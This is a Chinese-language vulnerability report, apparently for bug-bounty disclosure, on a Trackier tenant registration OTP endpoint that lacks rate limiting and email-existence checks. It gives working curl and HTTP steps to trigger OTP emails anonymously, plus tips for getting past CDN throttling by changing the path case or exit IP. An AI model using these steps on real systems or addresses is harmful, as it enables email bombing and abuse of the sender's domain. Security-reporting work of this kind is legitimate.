# Trackier 租户注册 OTP 发信接口：无频控 / 无邮箱存在性校验（邮件轰炸）

## 资产定位
- 入口主机：`https://app.<tenant>.trackier.io`（Trackier 白标租户，PHP + SwiftMVC）
- 注册页：`GET /register.html` → 页面内嵌 `<input type="hidden" name="token" id="csrfToken" value="...">`
- 发信接口：`POST /publisher/sendVerificationCodeToEmail.json`

## 前置条件
1. 目标主机 HTTPS 可达，无需 Cloudflare 挑战拦截。
2. **无需任何账号/登录态**。
3. 仅需一次匿名 `GET /register.html` 取得的 `csrfToken` 和随附 `PHPSESSID`（两者必须来自同一会话）。
4. 准备一个自己可控的收件邮箱（如 mailsac 公共收件箱）用于验证真实投递；不要对真实用户地址做批量测试。

## 复现步骤

### 步骤 1：匿名取 token

```http
GET /register.html HTTP/1.1
Host: app.<tenant>.trackier.io
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
```

响应（200，约 14KB）：

```http
Set-Cookie: PHPSESSID=<PHPSESSID>; path=/; ...
...
<input type="hidden" name="token" id="csrfToken" value="<CSRF_TOKEN>">
```

curl 等价：

```bash
curl -sk -c jar.txt https://app.<tenant>.trackier.io/register.html -o reg.html
grep -o 'id="csrfToken" value="[^"]*"' reg.html
```

### 步骤 2：触发 OTP 邮件

```http
POST /publisher/sendVerificationCodeToEmail.json HTTP/1.1
Host: app.<tenant>.trackier.io
Cookie: PHPSESSID=<PHPSESSID>
X-JSON-API: SwiftMVC
X-Requested-With: XMLHttpRequest
Referer: https://app.<tenant>.trackier.io/register.html
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="email"

<your-mailbox>@mailsac.com
------X
Content-Disposition: form-data; name="csrfToken"

<CSRF_TOKEN>
------X--
```

响应（200，约 5.9KB）：

```json
{"start":"2026-10-30","end":"2026-11-06","message":"Check your email for Verification Code","success":true,"__token":"<NEW_TOKEN>"}
```

curl 等价：

```bash
curl -sk -b jar.txt -X POST \
  -H 'X-JSON-API: SwiftMVC' -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Referer: https://app.<tenant>.trackier.io/register.html' \
  -F 'email=<your-mailbox>@mailsac.com' \
  -F 'csrfToken=<CSRF_TOKEN>' \
  https://app.<tenant>.trackier.io/publisher/sendVerificationCodeToEmail.json
```

### 步骤 3：确认真实投递

查看收发件箱，应收到：

- 主题：`Your One Time Password for registration`
- 正文：`Your verification code is: <6 位数字>`
- 发件人：`Trackier Team <info@<租户发信域>>`

### 步骤 4：频控测试

对同一邮箱重复「步骤 1 → 步骤 2」，每次重新取新 token，间隔约 1 秒，连发 3 次。

### 步骤 5：邮箱存在性差分

对以下几类地址各发一次，比较回包：

- 已注册账号
- 明显未注册的随机地址
- 真实企业公开邮箱（如 `support@<目标域>`）

## 判据

| 判定项 | 期望现象 | 说明 |
|---|---|---|
| 接口可达且无需登录 | 200 + `{"success":true,"message":"Check your email for Verification Code"}` | 无账号、无验证码、无图形校验 |
| 真实投递 | 收件箱出现 OTP 邮件（含 6 位 code） | 排除空回包/假成功 |
| 无频控 | 同地址 1s 间隔 3 次 → 3/3 success=true，收件箱 3 封 | 可放大为邮件轰炸 |
| 无邮箱存在性校验 | 已注册/未注册/企业邮箱回包完全同型 | 任意地址均可投递 |
| token 防重放 | 复用同 token 或去掉 cookie → `{"success":false,"message":"Token Expired! Please try again"}` | 只挡重放，不挡无限量新请求 |

## 失败时的常见原因

1. **返回 `Token Expired! Please try again`**
   - token 已被使用过（一次性），或提交时没带同一 `PHPSESSID`，或跨会话取用。
   - 解决：每次发送前重新 `GET /register.html`，token 与 cookie 同源使用。

2. **404 / 非 JSON 回包**
   - 缺少 `X-JSON-API: SwiftMVC` 头，或路径拼错（注意是 `/publisher/sendVerificationCodeToEmail.json`）。

3. **429 / 403 / Cloudflare challenge**
   - 租户前置 CDN 限流。可尝试路径大小写变体、更换出口 IP；若始终拿不到 200 与真实邮件，则本条结论不适用。

4. **接口返回 success=true 但邮件没收到**
   - 先确认公共收件箱地址已创建、检查垃圾箱；SPF/DMARC 只影响投递落地，不影响接口返回。

## 影响面与边界

- **影响**：匿名者可对任意邮箱地址重复触发真实 OTP 邮件 → 骚扰/邮件轰炸、滥用租户第三方发信额度与域名声誉。
- **不是**：邮箱存在性 oracle —— 回包无差异，不能据此判断账号是否注册。
- **边界**：csrfToken 单次且绑会话，只防重放，不影响“每次取新 token”的无限量调用。